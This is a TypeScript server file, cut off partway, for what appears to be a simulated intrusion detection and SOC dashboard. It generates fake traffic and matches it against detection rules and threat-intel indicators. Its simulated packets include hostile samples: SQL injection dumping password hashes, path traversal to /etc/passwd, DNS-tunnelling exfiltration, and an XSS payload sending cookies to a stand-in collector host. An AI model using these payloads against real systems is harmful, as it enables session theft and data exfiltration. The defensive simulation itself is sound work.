import express from 'express';
import path from 'path';
import http from 'http';
import { createServer as createViteServer } from 'vite';
import { GoogleGenAI } from '@google/genai';
import { 
  Packet, Alert, DetectionRule, IOCThreat, 
  FirewallRule, SIEMConfig, IncidentReport, Protocol, Severity, RuleAction, AlertStatus 
} from './src/types';

// Initialize Express app
const app = express();
app.use(express.json());
const PORT = 3000;

// Gemini client initialization helper
let aiClient: GoogleGenAI | null = null;
function getGeminiClient(): GoogleGenAI | null {
  if (!aiClient) {
    const key = process.env.GEMINI_API_KEY;
    if (key && key !== 'MY_GEMINI_API_KEY') {
      aiClient = new GoogleGenAI({
        apiKey: key,
        httpOptions: {
          headers: {
            'User-Agent': 'aistudio-build',
          }
        }
      });
    }
  }
  return aiClient;
}

// In-Memory Database / State Model
let captureActive = true;
let totalPacketsCaptured = 12500;
let totalBytesCaptured = 8943200;
let mlConfidenceMultiplier = 1.0; // Slider multiplier from UI
let anomalyThreshold = 85;       // Learnt threshold score

// In-memory collections
let ipFirewall: FirewallRule[] = [
  { id: 'fw-1', blockedIp: '185.220.101.4', timestamp: new Date(Date.now() - 3600000).toISOString(), reason: 'Threat Intel: Known Malicious Tor Out Host', type: 'permanent' },
  { id: 'fw-2', blockedIp: '85.25.120.21', timestamp: new Date(Date.now() - 1800000).toISOString(), reason: 'Signature: SQL Injection brute scan', type: 'temporary', expiresAt: new Date(Date.now() + 1800000).toISOString() }
];

let siemConfig: SIEMConfig = {
  enabled: true,
  host: '10.24.1.15',
  port: 514,
  format: 'json',
  system: 'Elastic'
};

let customRules: DetectionRule[] = [
  { id: 'rule-1', name: 'Port Scan Attempt', protocol: 'TCP', severity: 'High', action: 'alert', enabled: true, category: 'Scans', threshold: 12, timeWindow: 30 },
  { id: 'rule-2', name: 'TCP SYN Flood Attack', protocol: 'TCP', severity: 'Critical', action: 'block', enabled: true, category: 'DoS', threshold: 50, timeWindow: 10 },
  { id: 'rule-3', name: 'UDP Flood Attempt', protocol: 'UDP', severity: 'High', action: 'drop', enabled: true, category: 'DoS', threshold: 40, timeWindow: 10 },
  { id: 'rule-4', name: 'ICMP Flooding Probe', protocol: 'ICMP', severity: 'Medium', action: 'alert', enabled: true, category: 'DoS', threshold: 15, timeWindow: 10 },
  { id: 'rule-5', name: 'SQL Injection Payload', protocol: 'HTTP', pattern: 'UNION\\s+SELECT|SELECT\\s+.*?\\s+FROM|UNION\\s+ALL\\s+SELECT|WHERE\\s+\\d+=\\d+', severity: 'Critical', action: 'block', enabled: true, category: 'Injection' },
  { id: 'rule-6', name: 'Cross-Site Scripting (XSS) Attempt', protocol: 'HTTP', pattern: '<script>|javascript:|onerror\\s*=|<img\\s+.*?\\s+onerror', severity: 'High', action: 'alert', enabled: true, category: 'Injection' },
  { id: 'rule-7', name: 'DNS Tunneling Probe', protocol: 'DNS', pattern: '[a-f0-9]{12,}\\.c2server\\.com|[a-f0-9]{16,}\\.dns', severity: 'High', action: 'block', enabled: true, category: 'Malware' },
  { id: 'rule-8', name: 'SSH Brute Force Trigger', protocol: 'TCP', pattern: 'SSH-2\\.0-OpenSSH|invalid\\s+user|root\\s+login\\s+failed', severity: 'Critical', action: 'block', enabled: true, category: 'BruteForce', threshold: 5, timeWindow: 20 },
  { id: 'rule-9', name: 'ARP Spoof Gateway Hijack', protocol: 'UDP', pattern: 'ARP-REPLY\\s+192\\.168\\.1\\.1\\s+IS\\s+([a-f0-9]{2}:){5}[a-f0-9]{2}', severity: 'Critical', action: 'alert', enabled: true, category: 'Spoofing' }
];

let threatIntelFeeds: IOCThreat[] = [
  { id: 'ioc-1', indicator: '185.220.101.4', type: 'IP', description: 'Malicious Node (Tor Outbound/C2 Proxy)', source: 'AbuseIPDB', lastUpdated: new Date().toISOString() },
  { id: 'ioc-2', indicator: '85.25.120.21', type: 'IP', description: 'SQLi Scanner Host in Germany', source: 'AlienVault OTX', lastUpdated: new Date().toISOString() },
  { id: 'ioc-3', indicator: '41.190.15.55', type: 'IP', description: 'Active SSH/HTTP Brute Forcer', source: 'EmergingThreats', lastUpdated: new Date().toISOString() },
  { id: 'ioc-4', indicator: 'malware-tunnel.dns.c2server.com', type: 'Domain', description: 'Known Active command and control (C2) DNS Tunneling domain', source: 'OpenPhish', lastUpdated: new Date().toISOString() },
  { id: 'ioc-5', indicator: 'e99a18c428cb38d5f260853678922e03', type: 'Hash', description: 'Trojan.Win32.CobaltStrike payload downloader hash', source: 'VirusTotal', lastUpdated: new Date().toISOString() }
];

// Historical logs populated as initial seeding
let alerts: Alert[] = [
  {
    id: 'alt-101',
    timestamp: new Date(Date.now() - 7200000).toISOString(),
    ruleName: 'Threat Intelligence Match: Malicious IP',
    threatType: 'Intrusion Intelligence Match',
    severity: 'Critical',
    srcIp: '185.220.101.4',
    destIp: '192.168.10.15',
    srcPort: 4443,
    destPort: 80,
    protocol: 'HTTP',
    description: 'Inbound session from known threat indicator IP registered on AbuseIPDB threat databases.',
    actionTaken: 'Intercepted and firewall block enforced permanently.',
    payloadSnippet: 'GET /index.php?id=../../../../etc/passwd HTTP/1.1\r\nHost: localinfra\r\nUser-Agent: Nikto',
    status: 'mitigated'
  },
  {
    id: 'alt-102',
    timestamp: new Date(Date.now() - 3600000).toISOString(),
    ruleName: 'SQL Injection Payload',
    threatType: 'Database Injection Attack',
    severity: 'Critical',
    srcIp: '85.25.120.21',
    destIp: '192.168.10.45',
    srcPort: 52119,
    destPort: 443,
    protocol: 'HTTP',
    description: 'Matched signature content SQL statement "UNION SELECT" attempt targeted at /api/user lookup path.',
    actionTaken: 'Connection dropped and source IP dynamic-blocked via local firewall policy.',
    payloadSnippet: 'POST /api/user/profile HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{"search": "admin\' UNION SELECT username, password_hash FROM users--"}',
    status: 'mitigated'
  },
  {
    id: 'alt-103',
    timestamp: new Date(Date.now() - 1200000).toISOString(),
    ruleName: 'Port Scan Attempt',
    threatType: 'Reconnaissance sweep',
    severity: 'High',
    srcIp: '192.168.1.180',
    destIp: '192.168.10.45',
    srcPort: 34500,
    destPort: 22,
    protocol: 'TCP',
    description: 'Vertical port sweep detected. Source host attempted connection to ports 21, 22, 23, 25, 80, 443, 3389 within a window of 30 seconds.',
    actionTaken: 'Alert triggered. Event forwarded. Threat level logged.',
    payloadSnippet: 'TCP FLAG [SYN] SrcPort: 34500 -> DestPort: 22 [Seq: 0 Win: 64240 Len: 0]',
    status: 'investigating'
  },
  {
    id: 'alt-104',
    timestamp: new Date(Date.now() - 600000).toISOString(),
    ruleName: 'DNS Tunneling Probe',
    threatType: 'Malware Exfiltration / Tunneling',
    severity: 'High',
    srcIp: '192.168.10.104',
    destIp: '8.8.8.8',
    srcPort: 60100,
    destPort: 53,
    protocol: 'DNS',
    description: 'Suspiciously large base16 string queried. Matched signature content *.c2server.com indicating interactive shell payload exfiltration.',
    actionTaken: 'DNS transaction dropped and alert dispatched to SOC.',
    payloadSnippet: 'DNS Query: 53514c696e6a656374696f6e5061796c6f61642d54657374.c2server.com [Type: TXT Class: IN]',
    status: 'unresolved'
  }
];

let forwardedSiemEvents: { timestamp: string; system: string; event: any }[] = [];

// SIEM Integrations API Simulator
function forwardToSIEM(alert: Alert) {
  if (!siemConfig.enabled) return;
  const eventTime = alert.timestamp || new Date().toISOString();
  const sysEvent = {
    timestamp: eventTime,
    event_type: 'NIDS_ALERT_FORWARDING',
    source_ip: alert.srcIp,
    destination_ip: alert.destIp,
    severity: alert.severity,
    description: `[NIDS ALERT] ${alert.ruleName}: ${alert.description}`,
    action_taken: alert.actionTaken,
    rule_matched: alert.ruleName,
    siem_target: siemConfig.system,
    raw_payload: alert.payloadSnippet
  };
  forwardedSiemEvents.unshift({
    timestamp: eventTime,
    system: siemConfig.system,
    event: sysEvent
  });
  if (forwardedSiemEvents.length > 200) forwardedSiemEvents.pop();
}

// Generate background packets and occasionally threat vectors
let packets: Packet[] = [];
const localIps = [
  '192.168.10.15', '192.168.10.45', '192.168.10.104', '192.168.10.210', 
  '192.168.10.88', '192.168.10.1'
];
const externalIps = [
  '142.250.72.46', '34.120.54.100', '198.51.100.12', '203.0.113.88', 
  '8.8.8.8', '1.1.1.1', '185.190.140.24', '104.244.42.1'
];
const benignEndpoints = [
  '/api/v1/health', '/static/logo.png', '/api/users/list', '/index.html',
  '/api/widgets/data', '/api/v2/metrics', '/products?category=tools', '/login'
];

interface TriggerAttackParams {
  type: string;
  sourceIp?: string;
  targetIp?: string;
}

// Inject packets into the buffer and matching rules
function injectPacket(p: Packet) {
  packets.unshift(p);
  totalPacketsCaptured++;
  totalBytesCaptured += p.size;
  if (packets.length > 500) packets.pop();

  if (!captureActive) return;

  // 1. Firewall check (Skip analyzing if already blocked, but simulate logs)
  const isBlocked = ipFirewall.some(f => f.blockedIp === p.srcIp);
  if (isBlocked) {
    return;
  }

  // 2. Threat Intel (IOC) Match
  const matchingIoc = threatIntelFeeds.find(ioc => 
    (ioc.type === 'IP' && ioc.indicator === p.srcIp) ||
    (ioc.type === 'Domain' && p.protocol === 'DNS' && p.payload.includes(ioc.indicator))
  );

  if (matchingIoc) {
    const alertId = 'alt-' + Math.floor(Math.random() * 900000 + 100000);
    const newAlert: Alert = {
      id: alertId,
      timestamp: new Date().toISOString(),
      ruleName: `Threat Intelligence Match: Malicious ${matchingIoc.type}`,
      threatType: 'Intrusion Intelligence Match',
      severity: 'Critical',
      srcIp: p.srcIp,
      destIp: p.destIp,
      srcPort: p.srcPort,
      destPort: p.destPort,
      protocol: p.protocol,
      description: `Matched loaded Indicators of Compromise (IOC) from feed source "${matchingIoc.source}". description: ${matchingIoc.description}`,
      actionTaken: 'Intercepted and firewall block enforced.',
      payloadSnippet: p.payload,
      status: 'unresolved',
      packetId: p.id
    };
    alerts.unshift(newAlert);
    if (!ipFirewall.some(f => f.blockedIp === p.srcIp)) {
      ipFirewall.push({
        id: 'fw-' + Math.random().toString(36).substr(2, 5),
        blockedIp: p.srcIp,
        timestamp: new Date().toISOString(),
        reason: `Threat Intelligence IOC Match [${matchingIoc.source}]`,
        type: 'temporary',
        expiresAt: new Date(Date.now() + 600000).toISOString() // 10 mins block
      });
    }
    forwardToSIEM(newAlert);
    return;
  }

  // 3. Signature Matching
  for (const rule of customRules) {
    if (!rule.enabled) continue;

    // Filter protocol
    if (rule.protocol !== 'ANY' && rule.protocol !== p.protocol) {
      if (rule.protocol === 'HTTP' && p.protocol === 'TCP' && (p.destPort === 80 || p.destPort === 443 || p.payload.includes('HTTP/1.'))) {
        // Continue to HTTP payload content check
      } else {
        continue;
      }
    }

    // Pattern matching in payload
    if (rule.pattern) {
      const regex = new RegExp(rule.pattern, 'i');
      if (regex.test(p.payload)) {
        triggerAlert(rule, p);
        return; // Break to avoid stacked alerts for the exact same packet
      }
    }
  }

  // 4. Port scan and Flood aggregation logic
  detectAggregatedAttacks(p);
}

// Keep sliding aggregate counters in memory for brute forces/floods/scans
const hostWindowMap = new Map<string, { count: number; firstSeen: number; portsChecked: Set<number> }>();

function detectAggregatedAttacks(p: Packet) {
  const timeLimitMs = 15000; // 15s window
  const now = Date.now();

  // UDP Flood check
  if (p.protocol === 'UDP') {
    const key = `udp_flood:${p.srcIp}`;
    const tracking = hostWindowMap.get(key) || { count: 0, firstSeen: now, portsChecked: new Set() };
    if (now - tracking.firstSeen > timeLimitMs) {
      tracking.count = 1;
      tracking.firstSeen = now;
    } else {
      tracking.count++;
    }
    hostWindowMap.set(key, tracking);

    const rule = customRules.find(r => r.id === 'rule-3');
    if (rule && rule.enabled && tracking.count >= (rule.threshold || 20)) {
      triggerThresholdAlert(rule, p, `UDP Excessive Burst: ${tracking.count} datagrams in short sequence which breaches DoS floor thresholds.`);
      hostWindowMap.delete(key);
    }
  }

  // ICMP flood check
  if (p.protocol === 'ICMP') {
    const key = `icmp_flood:${p.srcIp}`;
    const tracking = hostWindowMap.get(key) || { count: 0, firstSeen: now, portsChecked: new Set() };
    if (now - tracking.firstSeen > timeLimitMs) {
      tracking.count = 1;
      tracking.firstSeen = now;
    } else {
      tracking.count++;
    }
    hostWindowMap.set(key, tracking);

    const rule = customRules.find(r => r.id === 'rule-4');
    if (rule && rule.enabled && tracking.count >= (rule.threshold || 15)) {
      triggerThresholdAlert(rule, p, `ICMP Ping flood suspected: ${tracking.count} echo requests within ${timeLimitMs/1000}s from source network.`);
      hostWindowMap.delete(key);
    }
  }

  // TCP Port sweep check
  if (p.protocol === 'TCP') {
    const key = `port_scan:${p.srcIp}`;
    const tracking = hostWindowMap.get(key) || { count: 0, firstSeen: now, portsChecked: new Set() };
    if (now - tracking.firstSeen > 30000) { // 30s port scan window
      tracking.count = 1;
      tracking.firstSeen = now;
      tracking.portsChecked.clear();
      tracking.portsChecked.add(p.destPort);
    } else {
      tracking.portsChecked.add(p.destPort);
      tracking.count = tracking.portsChecked.size;
    }
    hostWindowMap.set(key, tracking);

    const rule = customRules.find(r => r.id === 'rule-1');
    if (rule && rule.enabled && tracking.count >= (rule.threshold || 5)) {
      triggerThresholdAlert(rule, p, `Sequential dynamic port scanner mapping. Probed ${tracking.count} ports (${Array.from(tracking.portsChecked).join(',')}) indicating network sweep active.`);
      hostWindowMap.delete(key);
    }

    // SYN flood check
    if (p.payload.includes('TCP FLAG [SYN]')) {
      const syncKey = `syn_flood:${p.srcIp}`;
      const synTracking = hostWindowMap.get(syncKey) || { count: 0, firstSeen: now, portsChecked: new Set() };
      if (now - synTracking.firstSeen > 10000) { // 10s window
        synTracking.count = 1;
        synTracking.firstSeen = now;
      } else {
        synTracking.count++;
      }
      hostWindowMap.set(syncKey, synTracking);

      const synRule = customRules.find(r => r.id === 'rule-2');
      if (synRule && synRule.enabled && synTracking.count >= (synRule.threshold || 25)) {
        triggerThresholdAlert(synRule, p, `DDoS Alert: High density TCP Half-open half-connected handshake attempts (${synTracking.count} unique handshakes) without completion.`);
        hostWindowMap.delete(syncKey);
      }
    }
  }
}

function triggerAlert(rule: DetectionRule, p: Packet) {
  // Check if we already created an identical signature alert recently (within 5 seconds) to avoid spam
  const recentAlert = alerts.find(a => a.ruleName === rule.name && a.srcIp === p.srcIp && (Date.now() - new Date(a.timestamp).getTime() < 5000));
  if (recentAlert) return;

  const alertId = 'alt-' + Math.floor(Math.random() * 900000 + 100000);
  let actionText = '';
  switch (rule.action) {
    case 'block':
      actionText = 'Source IP blocked instantaneously via local firewall table and connection dropped.';
      if (!ipFirewall.some(f => f.blockedIp === p.srcIp)) {
        ipFirewall.push({
          id: 'fw-' + Math.random().toString(36).substr(2, 5),
          blockedIp: p.srcIp,
          timestamp: new Date().toISOString(),
          reason: `Automatic Rule: ${rule.name}`,
          type: 'temporary',
          expiresAt: new Date(Date.now() + 900000).toISOString() // Block for 15 mins
        });
      }
      break;
    case 'drop':
      actionText = 'Malicious network stream dropped without acknowledging upstream. Session destroyed.';
      break;
    case 'alert':
    default:
      actionText = 'Alert dispatched instantly to Security Operations Center dashboards & SIEM endpoint pipelines.';
      break;
  }

  const newAlert: Alert = {
    id: alertId,
    timestamp: new Date().toISOString(),
    ruleName: rule.name,
    threatType: rule.category,
    severity: rule.severity,
    srcIp: p.srcIp,
    destIp: p.destIp,
    srcPort: p.srcPort,
    destPort: p.destPort,
    protocol: p.protocol,
    description: `Rule Match triggered. Signature matched contents in TCP/UDP headers or ASCII transaction payload data. Pattern: "${rule.pattern || 'Traffic stats thresholds'}"`,
    actionTaken: actionText,
    payloadSnippet: p.payload,
    status: 'unresolved',
    packetId: p.id
  };

  alerts.unshift(newAlert);
  if (alerts.length > 300) alerts.pop();
  forwardToSIEM(newAlert);
}

function triggerThresholdAlert(rule: DetectionRule, p: Packet, descriptiveReason: string) {
  const recentAlert = alerts.find(a => a.ruleName === rule.name && a.srcIp === p.srcIp && (Date.now() - new Date(a.timestamp).getTime() < 12000));
  if (recentAlert) return;

  const alertId = 'alt-' + Math.floor(Math.random() * 900000 + 100000);
  let actionText = '';
  if (rule.action === 'block' || rule.action === 'drop') {
    actionText = `Connection blacklisted dynamically via firewall policy rules. Flow dropped.`;
    if (!ipFirewall.some(f => f.blockedIp === p.srcIp)) {
      ipFirewall.push({
        id: 'fw-' + Math.random().toString(36).substr(2, 5),
        blockedIp: p.srcIp,
        timestamp: new Date().toISOString(),
        reason: `Aggregated Rule Match: ${rule.name}`,
        type: 'temporary',
        expiresAt: new Date(Date.now() + 3600000).toISOString() // Block for 1 hour
      });
    }
  } else {
    actionText = `Security event published on SOC dashboard and syslog output pipelines.`;
  }

  const newAlert: Alert = {
    id: alertId,
    timestamp: new Date().toISOString(),
    ruleName: rule.name,
    threatType: rule.category,
    severity: rule.severity,
    srcIp: p.srcIp,
    destIp: p.destIp,
    srcPort: p.srcPort,
    destPort: p.destPort,
    protocol: p.protocol,
    description: descriptiveReason,
    actionTaken: actionText,
    payloadSnippet: p.payload,
    status: 'unresolved',
    packetId: p.id
  };

  alerts.unshift(newAlert);
  forwardToSIEM(newAlert);
}

// -------------------------------------------------------------
// TRAFFIC GENERATOR ENGINE
// Runs continuously every second to populate the SOC view
// -------------------------------------------------------------
let generatorTimer: NodeJS.Timeout | null = null;

function generateRegularTraffic() {
  if (!captureActive) return;

  // Generate 2-5 benign packets every second
  const counts = Math.floor(Math.random() * 4) + 2;
  for (let i = 0; i < counts; i++) {
    let isLocalToExt = Math.random() > 0.4;
    let src = isLocalToExt ? localIps[Math.floor(Math.random() * localIps.length)] : externalIps[Math.floor(Math.random() * externalIps.length)];
    let dest = isLocalToExt ? externalIps[Math.floor(Math.random() * externalIps.length)] : localIps[Math.floor(Math.random() * localIps.length)];
    
    let protocols: Protocol[] = ['TCP', 'UDP', 'ICMP', 'DNS', 'HTTP'];
    let proto = protocols[Math.floor(Math.random() * protocols.length)];
    
    let portSrc = Math.floor(Math.random() * 40000) + 20000;
    let portDest = 80;
    let payload = '';
    let size = Math.floor(Math.random() * 1200) + 64;
    let flagged = false;

    // 6% chance of injecting a malicious payload or malicious sender IP to naturally trigger a signature/intelligence alert
    const triggerMalicious = Math.random() < 0.06;
    if (triggerMalicious) {
      flagged = true;
      const attackType = Math.floor(Math.random() * 5);
      if (attackType === 0) {
        // IOC threat IP outbound (Tor node)
        src = '185.220.101.4';
        dest = localIps[Math.floor(Math.random() * localIps.length)];
        proto = 'HTTP';
        portDest = 80;
        payload = 'GET /administrator/index.php HTTP/1.1\r\nHost: intranet-server\r\nUser-Agent: Nikto Scanner';
      } else if (attackType === 1) {
        // SQL Injection payload match
        src = externalIps[Math.floor(Math.random() * externalIps.length)];
        dest = '192.168.10.45';
        proto = 'HTTP';
        portDest = 80;
        payload = 'POST /api/user/profile HTTP/1.1\r\n\r\n{"search": "admin\' UNION SELECT username, password_hash FROM users--"}';
      } else if (attackType === 2) {
        // XSS payload match
        src = externalIps[Math.floor(Math.random() * externalIps.length)];
        dest = '192.168.10.45';
        proto = 'HTTP';
        portDest = 80;
        payload = 'GET /search?query=<script>alert("XSS-probe")</script> HTTP/1.1';
      } else if (attackType === 3) {
        // DNS Tunneling domain match
        src = '192.168.10.104';
        dest = '8.8.8.8';
        proto = 'DNS';
        portDest = 53;
        payload = 'DNS Query standard lookup for a1b2c3d4e5f6.c2server.com [Class: IN Type: TXT]';
      } else {
        // SSH brute force event pattern
        src = '41.190.15.55';
        dest = '192.168.10.15';
        proto = 'TCP';
        portDest = 22;
        payload = 'SSH-2.0-OpenSSH\r\ninvalid user root login failed';
      }
    } else {
      if (proto === 'DNS') {
        portDest = 53;
        const domains = ['google.com', 'github.com', 'microsoft.com', 'aws.amazon.com', 'netflix.com', 'reddit.com', 'ai.studio', 'npmjs.org'];
        payload = `DNS Query standard lookup A Record for ${domains[Math.floor(Math.random() * domains.length)]} [Class: IN Type: A]`;
        size = Math.floor(Math.random() * 150) + 40;
      } else if (proto === 'HTTP') {
        portDest = Math.random() > 0.5 ? 443 : 80;
        const endpoint = benignEndpoints[Math.floor(Math.random() * benignEndpoints.length)];
        payload = `GET ${endpoint} HTTP/1.1\r\nHost: localapp.net\r\nAccept: application/json\r\nUser-Agent: Mozilla/5.0 Chrome`;
        size = Math.floor(Math.random() * 600) + 150;
      } else if (proto === 'ICMP') {
        portSrc = 0;
        portDest = 0;
        payload = `ICMP Echo Request [ping] ttl=64 sequential_checksum_id=${Math.floor(Math.random() * 1000)}`;
        size = 64;
      } else if (proto === 'TCP') {
        portDest = Math.random() > 0.5 ? 22 : 8080;
        payload = `TCP FLAG [ACK] Seq=${Math.floor(Math.random() * 100000)} Ack=${Math.floor(Math.random() * 100000)} Window=32768`;
      } else {
        portDest = Math.floor(Math.random() * 1000) + 10;
        payload = `UDP Raw transmission byte stream payload: ${Math.random().toString(36).substr(2, 10)}`;
      }
    }

    injectPacket({
      id: 'pkt-' + Math.random().toString(36).substr(2, 9),
      timestamp: new Date().toISOString(),
      srcIp: src,
      destIp: dest,
      srcPort: portSrc,
      destPort: portDest,
      protocol: proto,
      size,
      payload,
      flagged
    });
  }
}

// Setup background traffic generation loop on boot
function startTrafficGenerator() {
  if (generatorTimer) clearInterval(generatorTimer);
  generatorTimer = setInterval(() => {
    generateRegularTraffic();
  }, 1000);
}

// Programmatic attack simulator trigger
function triggerSimulatedAttack(p: TriggerAttackParams) {
  const attacker = p.sourceIp || '45.143.201.55';
  const victim = p.targetIp || '192.168.10.45';

  if (p.type === 'port_scan') {
    // Generate dozens of SYN packet attempts to various destination ports in rapid sequence
    const ports = [21, 22, 23, 25, 53, 80, 110, 443, 8080, 8443, 3306, 3389, 27017];
    ports.forEach((port, idx) => {
      setTimeout(() => {
        injectPacket({
          id: `pkt-scan-${idx}-${Math.random().toString(36).substr(2, 5)}`,
          timestamp: new Date().toISOString(),
          srcIp: attacker,
          destIp: victim,
          srcPort: 49000 + idx,
          destPort: port,
          protocol: 'TCP',
          size: 60,
          payload: `TCP FLAG [SYN] Seq=0 Win=1024 Len=0 Scan_probe_id=${idx}`,
          flagged: true
        });
      }, idx * 100);
    });
  } 
  else if (p.type === 'syn_flood') {
    // Fire dozens of quick SYN packet handshakes targeting a single port
    for (let i = 0; i < 55; i++) {
      setTimeout(() => {
        injectPacket({
          id: `pkt-synflood-${i}-${Math.random().toString(36).substr(2, 5)}`,
          timestamp: new Date().toISOString(),
          srcIp: `209.11.${Math.floor(Math.random() * 254)}.${Math.floor(Math.random() * 254)}`, // spoofed origin IPs
          destIp: victim,
          srcPort: 32000 + i,
          destPort: 80,
          protocol: 'TCP',
          size: 44,
          payload: `TCP FLAG [SYN] Seq=${i * 300} Ack=0 Win=512 Len=0 [SUSPICIOUS FLOOD]`,
          flagged: true
        });
      }, i * 30);
    }
  } 
  else if (p.type === 'sqli') {
    injectPacket({
      id: `pkt-sqli-${Math.random().toString(36).substr(2, 9)}`,
      timestamp: new Date().toISOString(),
      srcIp: attacker,
      destIp: victim,
      srcPort: 49200,
      destPort: 443,
      protocol: 'HTTP',
      size: 450,
      payload: `POST /api/v1/auth/login HTTP/1.1\r\nHost: localapi.corp\r\nContent-Type: application/json\r\n\r\n{"username": "admin' UNION SELECT NULL,password_hash,null FROM system_users--", "password": "pass"}`,
      flagged: true
    });
  } 
  else if (p.type === 'xss') {
    injectPacket({
      id: `pkt-xss-${Math.random().toString(36).substr(2, 9)}`,
      timestamp: new Date().toISOString(),
      srcIp: attacker,
      destIp: victim,
      srcPort: 50112,
      destPort: 80,
      protocol: 'HTTP',
      size: 380,
      payload: `GET /search?query=<script>fetch('http://malicious-collector.io/cookie?val='+document.cookie)</script> HTTP/1.1\r\nHost: app.corp\r\nUser-Agent: Curl`,
      flagged: true
    });
  } 
  else if (p.type === 'dns_tunnel') {
    // DNS tunnels typically query dynamic long hex domains
    const payloads = [
      '61646d696e206c6f67696e2070617373776f7264.c2server.com',
      '73656e64696e672064617461206f76657220646e73.c2server.com',
      '3132333435363738393020616263646566206768.c2server.com'
    ];
    payloads.forEach((payload, idx) => {
      setTimeout(() => {
        injectPacket({
          id: `pkt-dnstun-${idx}-${Math.random().toString(36).substr(2, 5)}`,
          timestamp: new Date().toISOString(),
          srcIp: '192.168.10.104', // Compromised insider host
          destIp: '8.8.8.8',
          srcPort: 5353,
          destPort: 53,
          protocol: 'DNS',
          size: 112,
          payload: `DNS Query resolving dynamic subdomain: ${payload} [Type: TXT]`,
          flagged: true
        });
      }, idx * 150);
    });
  } 
  else if (p.type === 'arp_spoof') {
    // Inject packet suggesting gateway IP points to local hacker machine MAC
    injectPacket({
      id: `pkt-arp-${Math.random().toString(36).substr(2, 9)}`,
      timestamp: new Date().toISOString(),
      srcIp: '192.168.10.88', // Malicious host inside network
      destIp: '255.255.255.255',
      srcPort: 0,
      destPort: 0,
      protocol: 'UDP',
      size: 42,
      payload: 'ARP-REPLY 192.168.1.1 IS 00:0C:29:3E:F2:A1 [POISONING MITM PROBE]',
      flagged: true
    });
  }
}

// -------------------------------------------------------------
// WEB API ROUTING
// -------------------------------------------------------------

// Security context overview API
app.get('/api/status', (req, res) => {
  const activeBlockedCount = ipFirewall.length;
  // Threat Distribution metrics
  const severityBreakdown = {
    Critical: alerts.filter(a => a.severity === 'Critical').length,
    High: alerts.filter(a => a.severity === 'High').length,
    Medium: alerts.filter(a => a.severity === 'Medium').length,
    Low: alerts.filter(a => a.severity === 'Low').length
  };
  
  res.json({
    captureActive,
    statistics: {
      totalPackets: totalPacketsCaptured,
      totalBytes: totalBytesCaptured,
      systemUptimeSeconds: Math.floor(process.uptime()),
    },
    alertsCount: alerts.length,
    blockedCount: activeBlockedCount,
    severityBreakdown,
    siemConfig,
    throughputHistory: Array.from({ length: 10 }).map((_, idx) => ({
      time: new Date(Date.now() - (10 - idx) * 3000).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }),
      packets: Math.floor(Math.random() * 20) + 10,
      bandwidthKbps: Math.floor(Math.random() * 150) + 20
    }))
  });
});

app.post('/api/control', (req, res) => {
  const { action } = req.body;
  if (action === 'start') {
    captureActive = true;
  } else if (action === 'stop') {
    captureActive = false;
  } else if (action === 'clear_logs') {
    alerts = [];
    packets = [];
  } else if (action === 'reset_traffic') {
    totalPacketsCaptured = 0;
    totalBytesCaptured = 0;
    packets = [];
    alerts = [];
  } else if (action === 'set_ml_confidence') {
    mlConfidenceMultiplier = req.body.multiplier || 1.0;
  }
  res.json({ success: true, captureActive, mlConfidenceMultiplier });
});

// Packets search & filter endpoints
app.get('/api/packets', (req, res) => {
  const { protocol, search, flagged } = req.query;
  let filtered = [...packets];

  if (protocol && protocol !== 'ALL') {
    filtered = filtered.filter(p => p.protocol === protocol);
  }
  if (flagged === 'true') {
    filtered = filtered.filter(p => p.flagged);
  }
  if (search) {
    const term = String(search).toLowerCase();
    filtered = filtered.filter(p => 
      p.srcIp.toLowerCase().includes(term) ||
      p.destIp.toLowerCase().includes(term) ||
      p.payload.toLowerCase().includes(term) ||
      String(p.destPort).includes(term)
    );
  }

  res.json(filtered.slice(0, 100)); // Return top 100 recent packets
});

// Alerts CRUD
app.get('/api/alerts', (req, res) => {
  const { severity, status, search } = req.query;
  let filtered = [...alerts];

  if (severity && severity !== 'ALL') {
    filtered = filtered.filter(a => a.severity === severity);
  }
  if (status && status !== 'ALL') {
    filtered = filtered.filter(a => a.status === status);
  }
  if (search) {
    const term = String(search).toLowerCase();
    filtered = filtered.filter(a => 
      a.ruleName.toLowerCase().includes(term) ||
      a.srcIp.toLowerCase().includes(term) ||
      a.destIp.toLowerCase().includes(term) ||
      a.description.toLowerCase().includes(term)
    );
  }

  res.json(filtered);
});

app.post('/api/alerts/:id/status', (req, res) => {
  const { id } = req.params;
  const { status } = req.body;
  const alert = alerts.find(a => a.id === id);
  if (alert) {
    alert.status = status as AlertStatus;
    res.json({ success: true, alert });
  } else {
    res.status(404).json({ error: 'Alert not found' });
  }
});

// Detection Rules CRUD
app.get('/api/rules', (req, res) => {
  res.json(customRules);
});

app.post('/api/rules', (req, res) => {
  const newRule: DetectionRule = {
    id: 'rule-' + Math.floor(Math.random() * 1000 + 10),
    name: req.body.name || 'New Custom Signature',
    protocol: req.body.protocol || 'TCP',
    pattern: req.body.pattern || '',
    threshold: req.body.threshold ? Number(req.body.threshold) : undefined,
    timeWindow: req.body.timeWindow ? Number(req.body.timeWindow) : undefined,
    severity: req.body.severity || 'Medium',
    action: req.body.action || 'alert',
    enabled: true,
    category: req.body.category || 'Custom'
  };
  customRules.push(newRule);
  res.json({ success: true, rule: newRule });
});

app.post('/api/rules/:id/toggle', (req, res) => {
  const { id } = req.params;
  const rule = customRules.find(r => r.id === id);
  if (rule) {
    rule.enabled = !rule.enabled;
    res.json({ success: true, rule });
  } else {
    res.status(404).json({ error: 'Rule not found' });
  }
});

app.delete('/api/rules/:id', (req, res) => {
  const { id } = req.params;
  const index = customRules.findIndex(r => r.id === id);
  if (index !== -1) {
    customRules.splice(index, 1);
    res.json({ success: true });
  } else {
    res.status(404).json({ error: 'Rule not found' });
  }
});

// Threat Intelligence CRUD
app.get('/api/threat-intel', (req, res) => {
  res.json(threatIntelFeeds);
});

app.post('/api/threat-intel', (req, res) => {
  const ioc: IOCThreat = {
    id: 'ioc-' + Math.floor(Math.random() * 1000 + 10),
    indicator: req.body.indicator,
    type: req.body.type || 'IP',
    description: req.body.description || 'Custom injected IOC threat seed.',
    source: req.body.source || 'Local Intelligence Feed',
    lastUpdated: new Date().toISOString()
  };
  threatIntelFeeds.push(ioc);
  res.json({ success: true, ioc });
});

app.delete('/api/threat-intel/:id', (req, res) => {
  const { id } = req.params;
  const index = threatIntelFeeds.findIndex(t => t.id === id);
  if (index !== -1) {
    threatIntelFeeds.splice(index, 1);
    res.json({ success: true });
  } else {
    res.status(404).json({ error: 'Threat metric not found' });
  }
});

// Firewall rules CRUD
